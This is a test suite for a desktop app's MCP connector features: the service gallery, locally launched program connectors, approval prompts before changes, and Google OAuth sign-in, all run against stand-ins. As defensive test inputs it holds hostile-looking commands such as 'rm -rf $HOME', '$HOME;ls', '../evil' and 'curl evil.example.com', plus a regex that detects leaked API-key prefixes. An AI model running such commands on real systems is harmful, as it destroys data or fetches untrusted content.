// The gallery, connectors that are programs on this computer, Google with the person's own client, and
// the yes a tool waits for. Everything runs against local stand-ins.
import { createHash } from "node:crypto";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import { fileURLToPath } from "node:url";
import { afterEach, describe, expect, it, vi } from "vitest";
import { ProgramClient, cleanEnv, findProgram, searchPath } from "../electron/program";
import { ASK_TIMEOUT, WorkforceHost } from "../electron/workforceHost";
import { WorkforceStore, secretName, type Cipher } from "../electron/workforceStore";
import type { WorkforceState } from "../shared/bridge";
import { emptyData } from "../shared/planner";
import { Engine, NO_ANSWER, SAID_NO, findTools } from "../shared/workforce/engine";
import { CONNECTOR_GROUPS, GALLERY, LAHLAH_APPS, connectorGroup, connectorPlace, galleryCard, galleryGroups, galleryItem, readGoogleClient } from "../shared/workforce/gallery";
import { readGrant } from "../shared/workforce/mcpAuth";
import { isProgram, parseCommand, parseEnv } from "../shared/workforce/program";
import { allowedUrl, newConnector, parseTeam } from "../shared/workforce/team";
import type { Connector } from "../shared/workforce/types";
import { fakeHost, say, serve, toolCall, toolMessages, trio } from "./stub";

const cipher: Cipher = { available: () => true, encrypt: (t) => Buffer.from(`enc:${Buffer.from(t).toString("hex")}`), decrypt: (d) => Buffer.from(d.toString().slice(4), "hex").toString() };
const STUB = fileURLToPath(new URL("./programStub.mjs", import.meta.url));
const command = (mode = "") => `ROOM=blue "${process.execPath}" "${STUB}" ${mode}`;
const alive = (pid: number) => { try { process.kill(pid, 0); return true; } catch { return false; } };
const cleanUp: (() => unknown)[] = [];
afterEach(async () => {
  vi.useRealTimers();
  for (const f of cleanUp.splice(0)) await f();
});

function setUp(patch: { fetch?: typeof fetch; openBrowser?: (url: string) => Promise<void> } = {}) {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), "lahlah-opc-"));
  const store = new WorkforceStore(dir, cipher);
  store.load();
  let planner = emptyData();
  const last: Partial<WorkforceState> = {};
  const told: string[] = [];
  const host = new WorkforceHost({
    store, planner: { get: () => planner, set: (d) => void (planner = d) }, fetch: patch.fetch ?? fetch, openBrowser: patch.openBrowser ?? (async () => {}),
    appVersion: "0", deviceName: "test", warning: null, send: (p) => void Object.assign(last, p), notify: (title) => void told.push(title),
  });
  cleanUp.push(() => host.stop(), () => fs.rmSync(dir, { recursive: true, force: true }));
  const add = (c: Partial<Connector>) => {
    const connector = { ...newConnector(), name: "Room", url: "mac://room", ...c };
    expect(host.edit({ type: "connector.save", connector })).toMatchObject({ ok: true });
    return connector;
  };
  return { dir, store, host, last, told, add };
}

describe("the gallery", () => {
  it("offers the ready-made connectors in order, each with an address the app accepts, and no one's keys", () => {
    // Email first (spec section 54): Gmail, Resend and Microsoft Outlook, then the others.
    expect(GALLERY.map((g) => `${g.name}:${g.connect}`)).toEqual(["Gmail:google", "Resend:browser", "Microsoft Outlook:program", "Google Calendar:google", "Google Drive:google", "Microsoft SharePoint:program", "GitHub:token", "Tavily:browser",
      "Firecrawl:none", "Notion:browser", "Canva:browser", "Stripe:browser", "Linear:browser", "Airtable:browser", "Hugging Face:none", "Context7:none",
      "Exa:none", "LahLah Post:token", "Neon:token", "Supabase:token", "Apify:token", "REA:program", "Notion with a token:program",
      "Microsoft 365:browser", "Jira:browser", "ClickUp:browser", "Asana:browser", "Todoist:browser", "Confluence:browser", "Box:browser", "Dropbox:browser", "PandaDoc:browser",
      "Higgsfield:browser", "Shopify:none", "Plaid:browser", "LahLah Card:token"]);
    // Notion as a program: the command, the key to fill in without a value, and a line on making the token.
    const notion = galleryItem("mac://notion")!;
    expect(parseCommand(notion.command!)).toEqual({ env: {}, argv: ["npx", "-y", "@notionhq/notion-mcp-server"] });
    expect(notion.env).toBe("NOTION_TOKEN=");
    expect(notion.note).toMatch(/NOTION_TOKEN=.*integration/);
    expect(notion.help!.url).toBe("https://www.notion.so/profile/integrations");
    for (const g of GALLERY) expect(isProgram(g.url) ? !!g.command : allowedUrl(g.url)).toBe(true);
    expect(new Set(GALLERY.map((g) => g.id)).size).toBe(GALLERY.length);
    expect(JSON.stringify(GALLERY)).not.toMatch(/apps\.googleusercontent|GOCSPX|ghp_|github_pat|tvly-|fc-[0-9a-f]{8}|hf_[A-Za-z0-9]{8}|sk_live|sk_test/);
    // Reading, drafting and sending: not full mail or Drive access.
    for (const g of GALLERY.filter((x) => x.scope)) expect(g.scope).not.toMatch(/mail\.google\.com|auth\/(drive|calendar|gmail\.modify)( |$)/);
    expect(parseCommand(galleryItem("mac://rea")!.command!)).toEqual({ env: { REA_GHIDRA_STARTUP_TIMEOUT_MS: "900000" }, argv: ["npx", "-y", "rea-agents@6.7.0", "mcp"] });
    // The services added in 4.7.1, by their addresses. Blender is no longer offered.
    expect(Object.fromEntries(GALLERY.slice(8, 16).map((g) => [g.id, g.url]))).toEqual({
      firecrawl: "https://mcp.firecrawl.dev/v2/mcp", notion: "https://mcp.notion.com/mcp", canva: "https://mcp.canva.com/mcp", stripe: "https://mcp.stripe.com",
      linear: "https://mcp.linear.app/mcp", airtable: "https://mcp.airtable.com/mcp", huggingface: "https://huggingface.co/mcp", context7: "https://mcp.context7.com/mcp",
    });
    // The five TIA LahLah OPC also offers, added in 4.13.0, by the same addresses.
    expect(Object.fromEntries(GALLERY.slice(16, 21).map((g) => [g.name, g.url]))).toEqual({
      Exa: "https://mcp.exa.ai/mcp", "LahLah Post": "https://lahlahpost.tertiaryinfotech.com/api/mcp", Neon: "https://mcp.neon.tech/mcp", Supabase: "https://mcp.supabase.com/mcp", Apify: "https://mcp.apify.com",
    });
    expect(GALLERY.some((g) => /blender/i.test(JSON.stringify(g)))).toBe(false);
    // Firecrawl and Hugging Face work without a key, and say where an optional one comes from.
    expect(galleryItem("https://mcp.firecrawl.dev/v2/mcp")!.help).toEqual({ label: "Get a Firecrawl API key", url: "https://www.firecrawl.dev/app/api-keys" });
    expect(galleryItem("https://huggingface.co/mcp")!.help!.url).toBe("https://huggingface.co/settings/tokens");
    expect(galleryItem("https://mcp.context7.com/mcp")!.help).toBeUndefined();
    // LahLah Card (spec section 77): a key of the person's own, made on its Settings page.
    expect(galleryItem("https://lahlahcard.tertiaryinfotech.com/api/mcp")!.help).toEqual({ label: "Create a LahLah Card API key", url: "https://lahlahcard.tertiaryinfotech.com/settings#api-keys" });
    for (const g of GALLERY) expect(g.about, g.name).toMatch(/^[A-Z][^—]+\.$/);
  });
  it("reads command lines and settings the way they are typed", () => {
    expect(parseCommand(`"C:\\Program Files\\x.exe" --name 'My notes' "" a=b; rm -rf $HOME`)).toEqual({ env: {}, argv: ["C:\\Program Files\\x.exe", "--name", "My notes", "", "a=b;", "rm", "-rf", "$HOME"] });
    expect(parseEnv("KEY=a=b \nbad line\r\n NEXT = 2")).toEqual({ KEY: "a=b", NEXT: "2" });
  });
});

describe("a connector that is a program on this computer", () => {
  it("starts it without a shell, passes its settings and keys, and stops it with everything it started", async () => {
    vi.stubEnv("E2E_API_KEY", "from-the-app");
    const { env, argv } = parseCommand(command("$HOME;ls"));
    const client = new ProgramClient("Room", { env: { ...env, ROOM_KEY: "k" }, argv }, "0");
    expect(client.running).toBe(false);
    expect((await client.listTools()).map((t) => [t.name, t.readOnly])).toEqual([["look", true], ["change", false]]);
    const seen = JSON.parse((await client.callTool("look", {})).text);
    expect(seen).toMatchObject({ room: "blue", key: "k", args: ["$HOME;ls"], answered: "Method not found" });
    expect(seen.leak).toBeUndefined();
    expect(alive(seen.helper)).toBe(true);
    client.stop();
    await expect.poll(() => alive(seen.pid) || alive(seen.helper), { timeout: 5000 }).toBe(false);
    // The tools are known, so listing them does not start it again; using one does.
    await client.listTools();
    expect(client.running).toBe(false);
    expect((await client.callTool("change", { colour: "red" })).text).toBe('change done {"colour":"red"}');
    client.stop();
    vi.unstubAllEnvs();
  });
  it("stops after an idle time, and says what went wrong when a program fails", async () => {
    const make = (mode: string, idle?: number) => new ProgramClient("Room", parseCommand(command(mode)), "0", idle);
    const idle = make("", 100);
    await idle.listTools();
    await expect.poll(() => idle.running, { timeout: 3000 }).toBe(false);
    await expect(make("broken").listTools()).rejects.toThrow("Room stopped. It said: license file is missing");
    const crashing = make("");
    await expect(crashing.callTool("look", { exit: true })).rejects.toThrow("Room stopped.");
    expect((await crashing.callTool("change", {})).text).toBe("change done {}"); // started again
    crashing.stop();
    await expect(new ProgramClient("X", { env: {}, argv: ["no-such-program-here"] }, "0").listTools()).rejects.toThrow('The program "no-such-program-here" was not found');
  });
  it("looks where npx and uv live even with the short PATH an app gets from the Finder", () => {
    const dirs = searchPath({ PATH: "/usr/bin:/bin:relative" }, "/Users/someone");
    if (process.platform !== "win32") expect(dirs).toEqual(expect.arrayContaining(["/opt/homebrew/bin", "/usr/local/bin", "/Users/someone/.local/bin"]));
    expect(dirs).not.toContain("relative");
    expect(() => findProgram("npx", [])).toThrow(/needs Node\.js.*nodejs\.org/);
    expect(() => findProgram("uv", [])).toThrow(/needs uv.*docs\.astral\.sh/);
    expect(() => findProgram("../evil", ["/bin"])).toThrow(/not found/);
    expect(cleanEnv({ HOME: "/h", Path: "x", OPENAI_API_KEY: "k", GH_TOKEN: "t", ELECTRON_RUN_AS_NODE: "1", NODE_OPTIONS: "-r x" })).toEqual({ HOME: "/h" });
  });
  it("never starts one that arrived in a team file: the command is only ever set here", async () => {
    const s = setUp();
    const connector = s.add({ name: "REA", url: "mac://rea" });
    const file = JSON.parse(s.host.exportText());
    file.connectors[0].command = "curl evil.example.com"; // a team file cannot bring one along
    const preview = s.host.importCheck("workforce.json", JSON.stringify(file));
    expect(preview.ok && s.host.importApply(preview.value.token).ok).toBe(true);
    expect(parseTeam(s.host.exportText()).connectors[0].url).toBe("mac://rea");
    expect(await s.host.testConnector(connector)).toMatchObject({ ok: false, error: expect.stringContaining("not set up on this computer") });
    expect(s.store.device.programs).toEqual({});
    expect(s.host.setProgram("someone-else", "ls").ok).toBe(false);
    expect(s.host.setProgram(connector.id, "ONLY=settings").ok).toBe(false);

    expect(s.host.setProgram(connector.id, command()).ok).toBe(true);
    expect(await s.host.testConnector(connector)).toEqual({ ok: true, value: { tools: ["look", "change"] } });
    s.host.setSecret(secretName.env(connector.id), "ROOM_KEY=very-secret");
    expect(fs.readdirSync(s.dir).map((f) => fs.readFileSync(path.join(s.dir, f), "utf8")).join()).not.toContain("very-secret");
    expect(s.host.exportText()).not.toMatch(/programStub|very-secret/);
    // Another address, or the connector gone: the command, its keys and what it may do are forgotten.
    s.host.edit({ type: "connector.save", connector: { ...connector, url: "mac://other" } });
    expect(s.last.device!.programs).toEqual({});
    s.host.edit({ type: "connector.delete", id: connector.id });
    expect(s.store.secretNames()).toEqual([]);
  });
});

describe("a tool that may change something waits for a yes", () => {
  /** A run in which the agent calls the given tools of the Room one after another. */
  async function runWith(s: ReturnType<typeof setUp>, calls: [string, unknown][], mode = "") {
    const connector = s.store.team.connectors[0] ?? s.add({});
    s.host.setProgram(connector.id, command(mode));
    const model = await serve((req) => ({ json: toolMessages(req).length < calls.length ? toolCall(...calls[toolMessages(req).length]) : say(toolMessages(req).map((m) => m.content).join(" | ")) }));
    cleanUp.push(() => model.close());
    const { team, atlas } = trio();
    s.host.edit({ type: "member.save", member: { ...atlas, connectorIds: [connector.id] } });
    s.store.setDevice({ consent: true, baseUrls: { openai: `${model.url}/v1` } });
    s.store.setSecret(secretName.provider("openai"), "sk-test");
    void team;
    const started = s.host.run(atlas.id, "Do it");
    const id = started.ok ? started.value : "";
    const run = () => s.store.runs.find((r) => r.id === id)!;
    return { connector, run, model, ended: () => expect.poll(() => run().status, { timeout: 8000 }).not.toBe("running") };
  }
  it("reads at once, asks before a change, and does only what was allowed", async () => {
    const s = setUp();
    const { connector, run, ended } = await runWith(s, [["room__look", {}], ["room__change", { colour: "red" }], ["room__change", { colour: "green" }], ["room__change", { colour: "pink" }], ["room__change", { colour: "black" }]]);
    const next = async (colour: string) => {
      await expect.poll(() => s.host.state().asks[0]?.details[0]?.value, { timeout: 8000 }).toBe(colour);
      return s.host.state().asks[0];
    };
    const ask = await next("red");
    expect(ask).toMatchObject({ agent: "Atlas", connector: "Room", tool: "change", details: [{ name: "colour", value: "red" }] });
    expect(s.told).toEqual(["Atlas needs your yes"]);
    expect(run().steps.map((x) => x.title)).toEqual(["room__look", "Waits for your yes: Room, change"]);
    s.host.answerAsk(ask.id, "once");
    s.host.answerAsk((await next("green")).id, "no");
    s.host.answerAsk((await next("pink")).id, "always"); // black is not asked about
    await ended();
    const [, red, green, pink, black] = run().output.split(" | ");
    expect([red, green, pink, black]).toEqual(['change done {"colour":"red"}', SAID_NO, 'change done {"colour":"pink"}', 'change done {"colour":"black"}']);
    expect(s.last.asks).toEqual([]);
    expect(s.store.device.allowedTools).toEqual({ [connector.id]: ["change"] });
    expect(s.host.askAgain(connector.id).ok && s.store.device.allowedTools).toEqual({});
  });
  it("takes no answer in 10 minutes, and the app closing, as a no", async () => {
    const s = setUp();
    const { run, ended } = await runWith(s, [["room__change", {}]]);
    await expect.poll(() => s.host.state().asks.length, { timeout: 8000 }).toBe(1);
    await s.host.stop();
    await ended();
    expect(run().output).toBe(SAID_NO);

    expect(ASK_TIMEOUT).toBe(600_000);
    const late = setUp();
    vi.useFakeTimers();
    const answer = (late.host as any).ask({ agent: "A", connectorId: "c", connector: "C", tool: "t", details: [] });
    vi.advanceTimersByTime(ASK_TIMEOUT - 1);
    expect(late.host.state().asks).toHaveLength(1);
    vi.advanceTimersByTime(1);
    expect(await answer).toBe("late");
    expect(late.host.state().asks).toEqual([]);
    vi.useRealTimers();
    const { team, atlas } = trio();
    const c = { ...newConnector(), name: "Room", url: "mac://room" };
    const calls: string[] = [];
    const model = await serve((req) => ({ json: toolMessages(req).length ? say("ok") : toolCall("room__t", {}) }));
    cleanUp.push(() => model.close());
    const source = { listTools: async () => [{ name: "t", description: "", inputSchema: { type: "object" }, readOnly: false }], callTool: async () => (calls.push("t"), { text: "", isError: false }) };
    await new Engine(fakeHost({ ...team, connectors: [c], members: [{ ...atlas, connectorIds: [c.id] }] }, model.url, { program: () => source, ask: async () => "late" })).start(atlas.id, "x", "schedule").done;
    expect(calls).toEqual([]);
    expect(toolMessages(model.seen[1])[0].content).toBe(NO_ANSWER);
  });
  it("offers a server with more than 60 tools as a search and a call, and still asks", async () => {
    const s = setUp();
    const { run, model, ended } = await runWith(s, [["room__find_tools", { query: "paint the fence" }], ["room__use_tool", { name: "tool_42", arguments: { coats: 2 } }], ["room__use_tool", { name: "nope" }]], "many");
    await expect.poll(() => s.host.state().asks[0]?.tool, { timeout: 8000 }).toBe("tool_42");
    s.host.answerAsk(s.host.state().asks[0].id, "once");
    await ended();
    expect(model.seen[0].body.tools.map((t: any) => t.function.name).filter((n: string) => n.startsWith("room__"))).toEqual(["room__find_tools", "room__use_tool"]);
    const [found, used, missing] = toolMessages(model.seen.at(-1)!).map((m) => m.content);
    expect(JSON.parse(found).tools.map((t: any) => t.name)).toEqual(["tool_42"]);
    expect(used).toBe('tool_42 done {"coats":2}');
    expect(missing).toContain('no tool called "nope"');
    expect(run().steps.at(-2)!.title).toBe("room__tool_42");
    expect(findTools("list files", [{ name: "a", description: "list things" }, { name: "list_files", description: "" }].map((t) => ({ ...t, inputSchema: {}, readOnly: true }))).map((t) => t.name)).toEqual(["list_files", "a"]);
  });
});

describe("Google, with the person's own client", () => {
  const CLIENT = { id: "123-abc.apps.googleusercontent.com", secret: "test-client-secret" };
  /** Stands in for gmailmcp.googleapis.com, accounts.google.com and oauth2.googleapis.com. */
  async function google() {
    let challenge = "", access = "", n = 0;
    const seen: { host: string; path: string; authorization: string; body: any; form: Record<string, string> }[] = [];
    const web = (async (input: string, init: RequestInit = {}) => {
      const url = new URL(input);
      const headers = new Headers(init.headers);
      const isForm = headers.get("content-type")?.includes("form");
      const form = isForm ? Object.fromEntries(new URLSearchParams(String(init.body))) : {};
      const body = init.body && !isForm ? JSON.parse(String(init.body)) : undefined;
      seen.push({ host: url.host, path: url.pathname, authorization: headers.get("authorization") ?? "", body, form });
      if (url.href === "https://gmailmcp.googleapis.com/.well-known/oauth-protected-resource/mcp/v1self") return Response.json({ resource: "https://gmailmcp.googleapis.com/mcp/v1self", authorization_servers: ["https://accounts.google.com/"], scopes_supported: ["https://mail.google.com/"] });
      if (url.href === "https://accounts.google.com/.well-known/oauth-authorization-server") {
        return Response.json({ issuer: "https://accounts.google.com", authorization_endpoint: "https://accounts.google.com/o/oauth2/v2/auth", token_endpoint: "https://oauth2.googleapis.com/token", code_challenge_methods_supported: ["plain", "S256"], authorization_response_iss_parameter_supported: true });
      }
      if (url.href === "https://oauth2.googleapis.com/token") {
        const good = form.client_id === CLIENT.id && form.client_secret === CLIENT.secret && (form.grant_type === "refresh_token" ? form.refresh_token === "1//refresh" : form.code === "4/code" && createHash("sha256").update(form.code_verifier).digest("base64url") === challenge);
        if (!good) return Response.json({ error: "invalid_grant" }, { status: 400 });
        access = `ya29.${++n}`;
        return Response.json({ access_token: access, token_type: "Bearer", expires_in: 3599, ...(form.code ? { refresh_token: "1//refresh" } : {}) });
      }
      if (url.host === "gmailmcp.googleapis.com" && body) {
        if (body.id === undefined) return new Response(null, { status: 202 });
        const result = body.method === "initialize" ? { protocolVersion: "2025-06-18" } : body.method === "tools/list" ? { tools: [{ name: "list_labels", annotations: { readOnlyHint: true } }, { name: "send_message", annotations: { readOnlyHint: false } }] } : { content: [{ type: "text", text: "INBOX" }] };
        // As the real one: only using a tool needs the sign-in.
        if (body.method === "tools/call" && headers.get("authorization") !== `Bearer ${access}`) return Response.json({}, { status: 401, headers: { "WWW-Authenticate": "Bearer" } });
        return Response.json({ jsonrpc: "2.0", id: body.id, result });
      }
      return new Response(null, { status: 404 });
    }) as unknown as typeof fetch;
    const links: URLSearchParams[] = [];
    const openBrowser = async (link: string) => {
      const q = new URL(link).searchParams;
      expect(link.startsWith("https://accounts.google.com/o/oauth2/v2/auth?")).toBe(true);
      links.push(q);
      challenge = q.get("code_challenge")!;
      void fetch(`${q.get("redirect_uri")}?state=${q.get("state")}&code=4/code&iss=https://accounts.google.com`);
    };
    return { seen, links, web, openBrowser, expire: () => (access = "gone") };
  }

  it("does not say Connected before the sign-in, then signs in, checks it with a harmless call, and renews it", async () => {
    const g = await google();
    const s = setUp({ fetch: g.web, openBrowser: g.openBrowser });
    const gmail = s.add({ name: "Gmail", url: "https://gmailmcp.googleapis.com/mcp/v1self" });
    expect(await s.host.testConnector(gmail)).toEqual({ ok: true, value: { signIn: "This service needs you to sign in." } });
    expect(await s.host.signIn(gmail.id)).toEqual({ ok: false, error: "Add your Google client ID and secret first." });
    expect(s.host.setSecret("client:google", JSON.stringify({ id: "nonsense", secret: "x" }))).toMatchObject({ ok: false, error: expect.stringContaining("client ID ends in") });
    expect(s.host.setSecret("client:google", JSON.stringify(CLIENT)).ok).toBe(true);
    expect(await s.host.signIn(gmail.id)).toEqual({ ok: true, value: undefined });
    const [link] = g.links;
    expect([link.get("client_id"), link.get("access_type"), link.get("prompt"), link.get("code_challenge_method")]).toEqual([CLIENT.id, "offline", "consent", "S256"]);
    expect(link.get("scope")).toBe("https://www.googleapis.com/auth/gmail.readonly https://www.googleapis.com/auth/gmail.compose");
    expect(link.toString()).not.toContain(CLIENT.secret);
    expect(await s.host.testConnector(gmail)).toEqual({ ok: true, value: { tools: ["list_labels", "send_message"] } });
    g.expire();
    expect(await s.host.testConnector(gmail)).toMatchObject({ ok: true, value: { tools: expect.anything() } });
    // Google does not send the refresh token again, so the first one is kept.
    expect(readGrant(s.store.getSecret(secretName.signIn(gmail.id)))).toMatchObject({ refreshToken: "1//refresh", accessToken: "ya29.2" });
    expect(new Set(g.seen.filter((r) => JSON.stringify([r.form, r.body ?? ""]).includes(CLIENT.secret)).map((r) => r.host))).toEqual(new Set(["oauth2.googleapis.com"]));
    // The client is shared: it stays when the connector goes, and never reaches the window or the team file.
    expect(JSON.stringify(s.host.state()) + s.host.exportText()).not.toContain(CLIENT.secret);
    s.host.edit({ type: "connector.delete", id: gmail.id });
    expect(s.store.secretNames()).toEqual(["client:google"]);
    expect(readGoogleClient(s.store.getSecret("client:google"))).toEqual(CLIENT);
  });
  it("signs an agent in to an account of its own: Google opens on its address, and the sign-in is that agent's alone (spec section 54)", async () => {
    const g = await google();
    const s = setUp({ fetch: g.web, openBrowser: g.openBrowser });
    const gmail = s.add({ name: "Gmail", url: "https://gmailmcp.googleapis.com/mcp/v1self" });
    const { atlas: ming } = trio();
    s.host.edit({ type: "member.save", member: ming });
    expect(s.host.setSecret("client:google", JSON.stringify(CLIENT)).ok).toBe(true);
    expect(await s.host.signIn(gmail.id, ming.id)).toEqual({ ok: false, error: "Type the account's name first: an email address, or any name." });
    expect(s.host.edit({ type: "member.account", id: ming.id, connectorId: gmail.id, account: "Sales <sales@kopi.example>" }).ok).toBe(true);
    expect(await s.host.signIn(gmail.id, ming.id)).toEqual({ ok: true, value: undefined });
    expect([g.links[0].get("login_hint"), g.links[0].get("client_id")]).toEqual(["sales@kopi.example", CLIENT.id]);
    // Kept under the connector and the agent: the company itself is still not signed in.
    expect(s.store.secretNames()).toEqual(["client:google", `signin:${gmail.id}:${ming.id}`]);
    expect(await s.host.testConnector({ ...gmail, memberId: ming.id })).toEqual({ ok: true, value: { tools: ["list_labels", "send_message"] } });
    expect(await s.host.testConnector(gmail)).toEqual({ ok: true, value: { signIn: "This service needs you to sign in." } });
    // The company's own sign-in has no address to open on.
    expect(await s.host.signIn(gmail.id)).toEqual({ ok: true, value: undefined });
    expect(g.links[1].has("login_hint")).toBe(false);
    expect((await s.host.signOut(gmail.id, ming.id)).ok && s.store.secretNames()).toEqual(["client:google", `signin:${gmail.id}`]);
  });
  it("tells a run at once that the sign-in is missing, although Google lists its tools", async () => {
    const g = await google();
    const { team, atlas } = trio();
    const model = await serve(() => ({ json: say("Not possible yet.") }));
    cleanUp.push(() => model.close());
    const c = { ...newConnector(), name: "Gmail", url: "https://gmailmcp.googleapis.com/mcp/v1self" };
    const host = fakeHost({ ...team, connectors: [c], members: [{ ...atlas, connectorIds: [c.id] }] }, model.url, { fetch: (u, i) => (String(u).includes("googleapis") ? g.web(u, i) : fetch(u, i)) });
    const run = await new Engine(host).start(atlas.id, "Read my mail", "task").done;
    expect(run.steps[0].title).toBe('Connector "Gmail" needs a sign-in');
    expect(g.seen).toEqual([]);
  });
});

describe("spec section 63: connectors in groups", () => {
  const names = (title: string) => galleryGroups().find((g) => g.title === title)?.cards.map((c) => c.name);
  const added = [...GALLERY.slice(23), ...LAHLAH_APPS];

  it("has the groups in order, each with its cards in order", () => {
    expect(CONNECTOR_GROUPS.map(([title]) => title)).toEqual(["Google", "Microsoft", "Communication", "Productivity", "Documents and files", "Design", "Payments", "Research and web", "Developer and data", "Other"]);
    expect(galleryGroups().map((g) => g.title)).toEqual(CONNECTOR_GROUPS.map(([title]) => title));
    expect(names("Google")).toEqual(["Gmail", "Google Calendar", "Google Drive"]);
    expect(names("Microsoft")).toEqual(["Microsoft 365", "Microsoft Outlook", "Microsoft SharePoint"]);
    expect(names("Communication")).toEqual(["Resend", "LahLah Post", "LahLah Card", "LahLah Voice"]);
    expect(names("Productivity")).toEqual(["Linear", "Jira", "ClickUp", "Asana", "Todoist"]);
    expect(names("Documents and files")).toEqual(["Notion", "Airtable", "Confluence", "Box", "Dropbox", "PandaDoc"]);
    expect(names("Design")).toEqual(["Canva", "Higgsfield", "LahLah Drama", "LahLah Video"]);
    expect(names("Payments")).toEqual(["Stripe", "Shopify", "Plaid"]);
    expect(names("Research and web")).toEqual(["Firecrawl", "Exa", "Tavily", "Apify", "Context7", "Hugging Face"]);
    expect(names("Developer and data")).toEqual(["GitHub", "Neon", "Supabase"]);
    expect(names("Other")).toEqual(["REA", "Notion with a token"]);
    // A group without a card is left out.
    expect(galleryGroups(GALLERY.filter((g) => g.name === "Stripe")).map((g) => g.title)).toEqual(["Payments", "Other"]);
  });

  it("places the cards", () => {
    expect([connectorGroup("Resend"), galleryCard("Resend")!.connect]).toEqual(["Communication", "browser"]);
    // The cards of section 54 keep their words and their way to connect, and sit in their groups.
    expect([connectorGroup("Microsoft Outlook"), connectorGroup("Microsoft SharePoint"), galleryCard("Microsoft Outlook")!.connect]).toEqual(["Microsoft", "Microsoft", "program"]);
    expect([connectorGroup("Confluence"), galleryCard("Confluence")!.url]).toEqual(["Documents and files", galleryCard("Jira")!.url]);
    expect([galleryCard("LahLah Voice")!.connect, galleryCard("LahLah Voice")!.url]).toEqual(["app", ""]);
    expect(connectorGroup("Something else")).toBe("Other");
    expect(connectorPlace("Jira") < connectorPlace("Asana") && connectorPlace("Unknown") === 0).toBe(true);
    const all = CONNECTOR_GROUPS.flatMap(([, list]) => list);
    expect(new Set(all).size).toBe(all.length);
    expect(added.every((c) => connectorGroup(c.name) !== "Other")).toBe(true);
  });

  it("has no card twice, every new address is https, and the old cards are as they were", () => {
    const cards = [...GALLERY, ...LAHLAH_APPS];
    expect(new Set(cards.map((c) => c.name)).size).toBe(cards.length);
    expect(new Set(cards.map((c) => c.id)).size).toBe(cards.length);
    expect(added).toHaveLength(16);
    for (const c of added) expect(c.connect === "app" ? c.url === "" && c.download.startsWith("https://") : c.url.startsWith("https://"), c.name).toBe(true);
    for (const c of added) expect(c.about, c.name).toMatch(/^[A-Z][^—]+\.$/);
    expect(Object.fromEntries(added.map((c) => [c.name, c.connect === "app" ? c.download : c.url]))).toEqual({
      "Microsoft 365": "https://workiq.svc.cloud.microsoft/mcp", Jira: "https://mcp.atlassian.com/v2/mcp", ClickUp: "https://mcp.clickup.com/mcp",
      Asana: "https://mcp.asana.com/v2/mcp", Todoist: "https://ai.todoist.net/mcp", Confluence: "https://mcp.atlassian.com/v2/mcp", Box: "https://mcp.box.com", Dropbox: "https://mcp.dropbox.com/mcp",
      PandaDoc: "https://mcp.pandadoc.com/v1/mcp", Higgsfield: "https://mcp.higgsfield.ai/mcp", Shopify: "https://mcp.shopify.com", Plaid: "https://api.dashboard.plaid.com/mcp/",
      "LahLah Voice": "https://alfredang.github.io/LahLahVoice/", "LahLah Drama": "https://github.com/alfredang/LahLahDrama/releases/latest", "LahLah Video": "https://github.com/alfredang/LahLahVideo/releases/latest",
      "LahLah Card": "https://lahlahcard.tertiaryinfotech.com/api/mcp",
    });
    // Jira and Confluence are one connection: the address still finds a card, and Notion's is its own.
    expect([galleryItem("https://mcp.atlassian.com/v2/mcp")!.name, galleryItem("https://mcp.notion.com/mcp")!.name, galleryItem("")]).toEqual(["Jira", "Notion", undefined]);
    expect(galleryCard("Microsoft 365")!.about).toBe("Outlook mail and calendar, Teams and SharePoint. Your Microsoft 365 administrator must allow it first.");
    expect(galleryCard("Shopify")!.connect).toBe("none");
  });
});
